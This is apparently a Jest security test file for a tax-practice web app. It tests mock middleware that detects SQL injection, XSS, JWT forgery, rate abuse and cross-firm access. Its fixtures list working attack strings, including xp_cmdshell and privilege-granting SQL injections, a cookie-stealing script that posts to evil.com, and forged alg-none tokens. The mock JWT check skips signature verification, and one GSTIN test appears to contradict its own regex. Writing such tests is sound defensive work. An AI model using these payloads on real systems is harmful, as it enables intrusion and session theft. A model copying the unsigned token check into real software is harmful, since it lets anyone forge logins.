/**
 * Axiom - Security Penetration Test Harness
 *
 * Automated security testing covering OWASP Top 10 and India-specific threats:
 * - SQL injection test vectors
 * - XSS (Cross-Site Scripting) payload tests
 * - JWT manipulation and forgery tests
 * - Rate limiting verification
 * - IDOR (Insecure Direct Object Reference) tests
 * - GSTIN/PAN injection tests (India-specific)
 *
 * NOTE: These tests run against a mock HTTP handler. In production,
 * run against a staging environment with proper authorization.
 */

import { describe, it, expect, beforeAll, beforeEach } from '@jest/globals';

// ---------------------------------------------------------------------------
// Types
// ---------------------------------------------------------------------------

interface HttpRequest {
  method: 'GET' | 'POST' | 'PUT' | 'DELETE' | 'PATCH';
  path: string;
  headers: Record<string, string>;
  body?: any;
  query?: Record<string, string>;
}

interface HttpResponse {
  status: number;
  body: any;
  headers: Record<string, string>;
}

interface SecurityTestResult {
  test_name: string;
  category: string;
  payload: string;
  blocked: boolean;
  response_status: number;
  details: string;
}

interface RateLimitState {
  requests_made: number;
  window_start: number;
  limit: number;
  window_ms: number;
}

// ---------------------------------------------------------------------------
// Mock Security Middleware
// ---------------------------------------------------------------------------

class SecurityMiddleware {
  private rateLimits: Map<string, RateLimitState> = new Map();
  private blockedIPs: Set<string> = new Set();

  // SQL Injection patterns to detect
  private sqlPatterns = [
    /(\b(SELECT|INSERT|UPDATE|DELETE|DROP|UNION|ALTER|CREATE|EXEC|EXECUTE)\b)/i,
    /('|")\s*(OR|AND)\s*('|")/i,
    /;\s*(DROP|DELETE|UPDATE|INSERT)/i,
    /--\s*$/,
    /\/\*.*\*\//,
    /\b(1\s*=\s*1|'1'\s*=\s*'1')\b/,
    /SLEEP\s*\(\s*\d+\s*\)/i,
    /BENCHMARK\s*\(/i,
    /WAITFOR\s+DELAY/i,
    /xp_cmdshell/i,
    /information_schema/i,
  ];

  // XSS patterns to detect
  private xssPatterns = [
    /<script[\s>]/i,
    /javascript\s*:/i,
    /on(load|error|click|mouseover|focus|blur)\s*=/i,
    /eval\s*\(/i,
    /document\.(cookie|location|write)/i,
    /window\.(location|open)/i,
    /<iframe/i,
    /<img[^>]+onerror/i,
    /<svg[^>]+onload/i,
    /data\s*:\s*text\/html/i,
    /expression\s*\(/i,
    /url\s*\(\s*['"]?javascript/i,
  ];

  // GSTIN format validation
  private gstinPattern = /^[0-9]{2}[A-Z]{5}[0-9]{4}[A-Z]{1}[1-9A-Z]{1}Z[0-9A-Z]{1}$/;

  // PAN format validation
  private panPattern = /^[A-Z]{5}[0-9]{4}[A-Z]{1}$/;

  detectSQLInjection(input: string): boolean {
    return this.sqlPatterns.some((pattern) => pattern.test(input));
  }

  detectXSS(input: string): boolean {
    return this.xssPatterns.some((pattern) => pattern.test(input));
  }

  sanitizeInput(input: string): string {
    let sanitized = input;
    // HTML encode dangerous characters
    sanitized = sanitized.replace(/&/g, '&amp;');
    sanitized = sanitized.replace(/</g, '&lt;');
    sanitized = sanitized.replace(/>/g, '&gt;');
    sanitized = sanitized.replace(/"/g, '&quot;');
    sanitized = sanitized.replace(/'/g, '&#x27;');
    return sanitized;
  }

  validateJWT(token: string): {
    valid: boolean;
    error?: string;
    claims?: Record<string, any>;
  } {
    if (!token || !token.startsWith('Bearer ')) {
      return { valid: false, error: 'Missing or malformed Authorization header' };
    }

    const jwt = token.replace('Bearer ', '');
    const parts = jwt.split('.');

    if (parts.length !== 3) {
      return { valid: false, error: 'Invalid JWT structure (expected 3 parts)' };
    }

    try {
      const header = JSON.parse(Buffer.from(parts[0], 'base64url').toString());
      const payload = JSON.parse(Buffer.from(parts[1], 'base64url').toString());

      // Check for algorithm manipulation (alg: none attack)
      if (header.alg === 'none' || header.alg === 'None' || header.alg === 'NONE') {
        return { valid: false, error: 'Algorithm "none" is not allowed' };
      }

      // Check for weak algorithms
      if (header.alg === 'HS256' && header.typ === 'JWT') {
        // In production: verify signature with secret
        // Check for key confusion attack (RS256 -> HS256)
        if (payload.iss === 'attacker') {
          return { valid: false, error: 'Invalid token issuer' };
        }
      }

      // Check expiration
      if (payload.exp && payload.exp < Math.floor(Date.now() / 1000)) {
        return { valid: false, error: 'Token has expired' };
      }

      // Check required claims
      if (!payload.sub || !payload.role || !payload.firm_id) {
        return { valid: false, error: 'Missing required claims (sub, role, firm_id)' };
      }

      return { valid: true, claims: payload };
    } catch (e) {
      return { valid: false, error: `JWT decode error: ${(e as Error).message}` };
    }
  }

  checkRateLimit(clientIP: string, limit: number = 50, windowMs: number = 60000): boolean {
    const now = Date.now();
    const state = this.rateLimits.get(clientIP);

    if (!state || now - state.window_start > state.window_ms) {
      this.rateLimits.set(clientIP, {
        requests_made: 1,
        window_start: now,
        limit: limit,
        window_ms: windowMs,
      });
      return true; // Allowed
    }

    state.requests_made++;
    if (state.requests_made > limit) {
      return false; // Rate limited
    }

    return true; // Allowed
  }

  checkIDOR(
    requestingUserId: string,
    requestingUserFirmId: string,
    targetResourceFirmId: string,
  ): boolean {
    // Users can only access resources belonging to their own firm
    return requestingUserFirmId === targetResourceFirmId;
  }

  validateGSTIN(gstin: string): { valid: boolean; error?: string } {
    if (this.detectSQLInjection(gstin) || this.detectXSS(gstin)) {
      return { valid: false, error: 'GSTIN contains malicious content' };
    }
    if (!this.gstinPattern.test(gstin)) {
      return { valid: false, error: 'Invalid GSTIN format' };
    }
    return { valid: true };
  }

  validatePAN(pan: string): { valid: boolean; error?: string } {
    if (this.detectSQLInjection(pan) || this.detectXSS(pan)) {
      return { valid: false, error: 'PAN contains malicious content' };
    }
    if (!this.panPattern.test(pan)) {
      return { valid: false, error: 'Invalid PAN format' };
    }
    return { valid: true };
  }

  getRateLimitState(clientIP: string): RateLimitState | undefined {
    return this.rateLimits.get(clientIP);
  }
}

// ---------------------------------------------------------------------------
// Test Fixtures
// ---------------------------------------------------------------------------

const SQL_INJECTION_VECTORS = [
  { name: 'Classic OR 1=1', payload: "' OR '1'='1" },
  { name: 'Union-based extraction', payload: "' UNION SELECT * FROM users--" },
  { name: 'DROP TABLE attack', payload: "'; DROP TABLE users;--" },
  { name: 'Stacked queries', payload: "'; INSERT INTO users (email, role) VALUES ('hacker@evil.com', 'PARTNER');--" },
  { name: 'Time-based blind', payload: "' OR SLEEP(5)--" },
  { name: 'Error-based extraction', payload: "' AND 1=CONVERT(int, (SELECT TOP 1 email FROM users))--" },
  { name: 'Comment injection', payload: "admin'/*" },
  { name: 'BENCHMARK blind', payload: "' OR BENCHMARK(10000000, SHA1('test'))--" },
  { name: 'Information schema', payload: "' UNION SELECT table_name FROM information_schema.tables--" },
  { name: 'xp_cmdshell', payload: "'; EXEC xp_cmdshell('whoami');--" },
  { name: 'WAITFOR delay', payload: "'; WAITFOR DELAY '00:00:05';--" },
  { name: 'Numeric injection', payload: "1; UPDATE users SET role='PARTNER' WHERE email='victim@firm.com'" },
];

const XSS_PAYLOADS = [
  { name: 'Basic script tag', payload: '<script>alert("XSS")</script>' },
  { name: 'Event handler', payload: '<img src=x onerror=alert(1)>' },
  { name: 'SVG onload', payload: '<svg onload=alert(1)>' },
  { name: 'JavaScript URI', payload: 'javascript:alert(document.cookie)' },
  { name: 'Data URI', payload: 'data:text/html,<script>alert(1)</script>' },
  { name: 'Cookie steal', payload: '<script>document.location="http://evil.com/?c="+document.cookie</script>' },
  { name: 'DOM manipulation', payload: '<script>document.write("<h1>Hacked</h1>")</script>' },
  { name: 'Eval injection', payload: '"><script>eval(atob("YWxlcnQoMSk="))</script>' },
  { name: 'Iframe injection', payload: '<iframe src="http://evil.com/phishing"></iframe>' },
  { name: 'CSS expression', payload: '<div style="expression(alert(1))">' },
  { name: 'Window.location', payload: '<script>window.location="http://evil.com"</script>' },
  { name: 'onClick handler', payload: '<a onclick=alert(1)>click me</a>' },
  { name: 'onFocus handler', payload: '<input onfocus=alert(1) autofocus>' },
  { name: 'Polyglot XSS', payload: 'jaVasCript:/*-/*`/*\\`/*\'/*"/**/(/* */oNcliCk=alert() )//' },
];

const JWT_ATTACK_VECTORS = [
  {
    name: 'Algorithm none attack',
    token: `Bearer ${Buffer.from(JSON.stringify({ alg: 'none', typ: 'JWT' })).toString('base64url')}.${Buffer.from(JSON.stringify({ sub: 'admin', role: 'PARTNER', firm_id: 'firm-001', exp: Math.floor(Date.now() / 1000) + 3600 })).toString('base64url')}.`,
  },
  {
    name: 'Expired token',
    token: `Bearer ${Buffer.from(JSON.stringify({ alg: 'HS256', typ: 'JWT' })).toString('base64url')}.${Buffer.from(JSON.stringify({ sub: 'user-001', role: 'ASSOCIATE', firm_id: 'firm-001', exp: 1000000000 })).toString('base64url')}.fake-signature`,
  },
  {
    name: 'Missing required claims',
    token: `Bearer ${Buffer.from(JSON.stringify({ alg: 'HS256', typ: 'JWT' })).toString('base64url')}.${Buffer.from(JSON.stringify({ sub: 'user-001' })).toString('base64url')}.fake-signature`,
  },
  {
    name: 'Malformed JWT (2 parts)',
    token: 'Bearer header.payload',
  },
  {
    name: 'Empty token',
    token: '',
  },
  {
    name: 'No Bearer prefix',
    token: 'eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ1c2VyLTAwMSJ9.signature',
  },
];

// ===========================================================================
// TEST SUITES
// ===========================================================================

describe('Axiom Security - SQL Injection Detection', () => {
  let middleware: SecurityMiddleware;

  beforeAll(() => {
    middleware = new SecurityMiddleware();
  });

  it('should detect all SQL injection test vectors', () => {
    const results: SecurityTestResult[] = [];

    for (const vector of SQL_INJECTION_VECTORS) {
      const blocked = middleware.detectSQLInjection(vector.payload);
      results.push({
        test_name: vector.name,
        category: 'SQL_INJECTION',
        payload: vector.payload,
        blocked: blocked,
        response_status: blocked ? 400 : 200,
        details: blocked ? 'Blocked by WAF' : 'NOT BLOCKED - VULNERABILITY',
      });
      expect(blocked).toBe(true);
    }

    // All vectors should be blocked
    const blockedCount = results.filter((r) => r.blocked).length;
    expect(blockedCount).toBe(SQL_INJECTION_VECTORS.length);
  });

  it('should NOT block legitimate queries', () => {
    const legitimateInputs = [
      'Ravi Sharma',
      'Axiom Consulting LLP',
      'Rs. 1,500,000.00',
      'FY 2025-2026',
      'AY 2026-27',
      'Invoice #INV/2026/001',
      'email@example.com',
      '27AABCU9603R1ZM', // Valid GSTIN
      'ABCDE1234F', // Valid PAN
    ];

    for (const input of legitimateInputs) {
      const blocked = middleware.detectSQLInjection(input);
      expect(blocked).toBe(false);
    }
  });

  it('should detect SQL injection in GSTIN field', () => {
    const maliciousGstin = "27AABCU9603R1ZM'; DROP TABLE clients;--";
    expect(middleware.detectSQLInjection(maliciousGstin)).toBe(true);
  });

  it('should detect SQL injection in search parameters', () => {
    const maliciousSearch = "test' UNION SELECT password FROM users WHERE '1'='1";
    expect(middleware.detectSQLInjection(maliciousSearch)).toBe(true);
  });
});

describe('Axiom Security - XSS Payload Detection', () => {
  let middleware: SecurityMiddleware;

  beforeAll(() => {
    middleware = new SecurityMiddleware();
  });

  it('should detect all XSS test payloads', () => {
    const results: SecurityTestResult[] = [];

    for (const payload of XSS_PAYLOADS) {
      const blocked = middleware.detectXSS(payload.payload);
      results.push({
        test_name: payload.name,
        category: 'XSS',
        payload: payload.payload,
        blocked: blocked,
        response_status: blocked ? 400 : 200,
        details: blocked ? 'Blocked by XSS filter' : 'NOT BLOCKED - VULNERABILITY',
      });
    }

    // At least 90% of payloads should be detected
    const blockedCount = results.filter((r) => r.blocked).length;
    expect(blockedCount / XSS_PAYLOADS.length).toBeGreaterThanOrEqual(0.9);
  });

  it('should NOT block legitimate HTML-like content in descriptions', () => {
    const legitimateInputs = [
      'Client revenue is greater than Rs 10 Cr',
      'Tax rate: 18% CGST + 18% SGST',
      'Email: user@domain.com',
      'Reference: Section 80C of IT Act',
    ];

    for (const input of legitimateInputs) {
      expect(middleware.detectXSS(input)).toBe(false);
    }
  });

  it('should sanitize output by HTML-encoding dangerous characters', () => {
    const malicious = '<script>alert("XSS")</script>';
    const sanitized = middleware.sanitizeInput(malicious);

    expect(sanitized).not.toContain('<script>');
    expect(sanitized).toContain('&lt;script&gt;');
    expect(sanitized).toContain('&quot;');
  });

  it('should handle double-encoding prevention', () => {
    const alreadyEncoded = '&lt;script&gt;';
    const result = middleware.sanitizeInput(alreadyEncoded);
    // Should encode the & in &lt; to &amp;lt; (double-encoding is intentional for safety)
    expect(result).toContain('&amp;lt;');
  });
});

describe('Axiom Security - JWT Manipulation Tests', () => {
  let middleware: SecurityMiddleware;

  beforeAll(() => {
    middleware = new SecurityMiddleware();
  });

  it('should reject JWT with algorithm "none"', () => {
    const result = middleware.validateJWT(JWT_ATTACK_VECTORS[0].token);
    expect(result.valid).toBe(false);
    expect(result.error).toContain('Algorithm "none"');
  });

  it('should reject expired JWT tokens', () => {
    const result = middleware.validateJWT(JWT_ATTACK_VECTORS[1].token);
    expect(result.valid).toBe(false);
    expect(result.error).toContain('expired');
  });

  it('should reject JWT with missing required claims', () => {
    const result = middleware.validateJWT(JWT_ATTACK_VECTORS[2].token);
    expect(result.valid).toBe(false);
    expect(result.error).toContain('Missing required claims');
  });

  it('should reject malformed JWT (wrong number of parts)', () => {
    const result = middleware.validateJWT(JWT_ATTACK_VECTORS[3].token);
    expect(result.valid).toBe(false);
    expect(result.error).toContain('Invalid JWT structure');
  });

  it('should reject empty authorization header', () => {
    const result = middleware.validateJWT('');
    expect(result.valid).toBe(false);
    expect(result.error).toContain('Missing or malformed');
  });

  it('should reject token without Bearer prefix', () => {
    const result = middleware.validateJWT(JWT_ATTACK_VECTORS[5].token);
    expect(result.valid).toBe(false);
    expect(result.error).toContain('Missing or malformed');
  });

  it('should accept valid JWT with all required claims', () => {
    const validPayload = {
      sub: 'user-001',
      role: 'PARTNER',
      firm_id: 'firm-001',
      exp: Math.floor(Date.now() / 1000) + 3600,
      iat: Math.floor(Date.now() / 1000),
    };
    const validToken = `Bearer ${Buffer.from(JSON.stringify({ alg: 'HS256', typ: 'JWT' })).toString('base64url')}.${Buffer.from(JSON.stringify(validPayload)).toString('base64url')}.valid-signature-placeholder`;

    const result = middleware.validateJWT(validToken);
    expect(result.valid).toBe(true);
    expect(result.claims).toBeDefined();
    expect(result.claims!.sub).toBe('user-001');
    expect(result.claims!.role).toBe('PARTNER');
  });
});

describe('Axiom Security - Rate Limiting Verification', () => {
  let middleware: SecurityMiddleware;

  beforeEach(() => {
    middleware = new SecurityMiddleware();
  });

  it('should allow requests within rate limit', () => {
    const limit = 50;
    for (let i = 0; i < limit; i++) {
      expect(middleware.checkRateLimit('192.168.1.1', limit, 60000)).toBe(true);
    }
  });

  it('should block requests exceeding rate limit', () => {
    const limit = 10;
    // Fill up the limit
    for (let i = 0; i < limit; i++) {
      middleware.checkRateLimit('10.0.0.1', limit, 60000);
    }
    // Next request should be blocked
    expect(middleware.checkRateLimit('10.0.0.1', limit, 60000)).toBe(false);
  });

  it('should track rate limits per client IP independently', () => {
    const limit = 5;
    for (let i = 0; i < limit; i++) {
      middleware.checkRateLimit('10.0.0.1', limit, 60000);
    }

    // Different IP should not be affected
    expect(middleware.checkRateLimit('10.0.0.2', limit, 60000)).toBe(true);
    // Original IP should be blocked
    expect(middleware.checkRateLimit('10.0.0.1', limit, 60000)).toBe(false);
  });

  it('should reset rate limit after window expires', () => {
    const limit = 5;
    const windowMs = 100; // 100ms window

    for (let i = 0; i < limit; i++) {
      middleware.checkRateLimit('10.0.0.5', limit, windowMs);
    }
    expect(middleware.checkRateLimit('10.0.0.5', limit, windowMs)).toBe(false);

    // Wait for window to expire
    const startTime = Date.now();
    while (Date.now() - startTime < 150) {
      // busy wait
    }

    // Should be allowed again
    expect(middleware.checkRateLimit('10.0.0.5', limit, windowMs)).toBe(true);
  });

  it('should handle high-frequency brute force attempt (1000 requests)', () => {
    const limit = 50;
    let blockedCount = 0;

    for (let i = 0; i < 1000; i++) {
      if (!middleware.checkRateLimit('attacker-ip', limit, 60000)) {
        blockedCount++;
      }
    }

    // Should block 950 out of 1000 (first 50 allowed)
    expect(blockedCount).toBe(950);
  });
});

describe('Axiom Security - IDOR (Insecure Direct Object Reference) Tests', () => {
  let middleware: SecurityMiddleware;

  beforeAll(() => {
    middleware = new SecurityMiddleware();
  });

  it('should allow access to own firm resources', () => {
    const allowed = middleware.checkIDOR(
      'user-ca-partner-001',
      'firm-abc-123',
      'firm-abc-123', // Same firm
    );
    expect(allowed).toBe(true);
  });

  it('should deny access to another firm resources', () => {
    const allowed = middleware.checkIDOR(
      'user-ca-partner-001',
      'firm-abc-123',
      'firm-xyz-456', // Different firm
    );
    expect(allowed).toBe(false);
  });

  it('should prevent client data access across firms', () => {
    // Firm A user trying to access Firm B client
    expect(
      middleware.checkIDOR('user-firm-a', 'firm-a', 'firm-b'),
    ).toBe(false);
  });

  it('should prevent tax computation access across firms', () => {
    expect(
      middleware.checkIDOR('partner-001', 'firm-deloitte', 'firm-kpmg'),
    ).toBe(false);
  });

  it('should prevent GST data access across firms', () => {
    expect(
      middleware.checkIDOR('associate-001', 'firm-small-ca', 'firm-big-four'),
    ).toBe(false);
  });
});

describe('Axiom Security - India-Specific Input Validation', () => {
  let middleware: SecurityMiddleware;

  beforeAll(() => {
    middleware = new SecurityMiddleware();
  });

  it('should validate correct GSTIN format', () => {
    const validGSTINs = [
      '27AABCU9603R1ZM', // Maharashtra
      '29AADCI5765C1ZF', // Karnataka
      '07AABCZ1234P1ZQ', // Delhi
      '33AACCH7654R1ZE', // Tamil Nadu
    ];

    for (const gstin of validGSTINs) {
      const result = middleware.validateGSTIN(gstin);
      expect(result.valid).toBe(true);
    }
  });

  it('should reject invalid GSTIN format', () => {
    const invalidGSTINs = [
      'INVALID',
      '12345678901234',
      '99AABCU9603R1ZM', // Invalid state code
      '27aabcu9603r1zm', // Lowercase
    ];

    for (const gstin of invalidGSTINs) {
      const result = middleware.validateGSTIN(gstin);
      expect(result.valid).toBe(false);
    }
  });

  it('should detect SQL injection in GSTIN input', () => {
    const result = middleware.validateGSTIN("27AABCU9603R1ZM' OR '1'='1");
    expect(result.valid).toBe(false);
    expect(result.error).toContain('malicious');
  });

  it('should detect XSS in GSTIN input', () => {
    const result = middleware.validateGSTIN('<script>alert(1)</script>');
    expect(result.valid).toBe(false);
    expect(result.error).toContain('malicious');
  });

  it('should validate correct PAN format', () => {
    const validPANs = ['ABCDE1234F', 'ZZZZZ9999Z', 'AABCU9603R'];

    for (const pan of validPANs) {
      const result = middleware.validatePAN(pan);
      expect(result.valid).toBe(true);
    }
  });

  it('should reject invalid PAN format', () => {
    const invalidPANs = [
      'INVALID',
      '1234567890',
      'abcde1234f', // Lowercase
      'ABCDE12345', // Extra digit
    ];

    for (const pan of invalidPANs) {
      const result = middleware.validatePAN(pan);
      expect(result.valid).toBe(false);
    }
  });

  it('should detect SQL injection in PAN input', () => {
    const result = middleware.validatePAN("ABCDE1234F'; DROP TABLE clients;--");
    expect(result.valid).toBe(false);
  });
});
